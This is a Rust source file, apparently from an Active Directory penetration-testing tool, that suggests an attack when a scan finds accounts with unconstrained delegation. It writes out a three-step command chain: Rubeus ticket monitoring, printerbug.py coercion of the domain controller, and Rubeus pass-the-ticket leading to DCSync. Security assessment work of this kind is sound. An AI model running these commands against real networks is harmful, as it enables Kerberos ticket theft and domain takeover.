use super::*;

pub(super) fn append(result: &ScanResult, dc: &str, suggestions: &mut Vec<AttackSuggestion>) {
    // Unconstrained delegation: TGT theft via coercion
    if !result.unconstrained_deleg.is_empty() {
        let host = sh_quote(&result.unconstrained_deleg[0].sam_account_name);
        suggestions.push(AttackSuggestion {
            id:       "unconstrained-deleg",
            title:    "Unconstrained delegation - TGT theft via coercion",
            severity: "CRITICAL",
            tool:     "printerbug.py / Rubeus",
            command:  format!(
                "# Step 1: Set up TGT monitor on host with unconstrained delegation\nRubeus.exe monitor /interval:5 /filteruser:DC01$\n\
                 # Step 2: Coerce DC auth to the delegating host:\nprinterbug.py '<domain>/<user>:<pass>' {dc} {host}\n\
                 # Step 3: Rubeus captures TGT => pass-the-ticket or DCSync\nRubeus.exe ptt /ticket:<base64_tgt>",
                dc = dc, host = host
            ),
            why: format!(
                "{} non-DC account(s) with unconstrained delegation - coerce DC authentication to capture TGT for DCSync/RBCD",
                result.unconstrained_deleg.len()
            ),
        });
    }
}
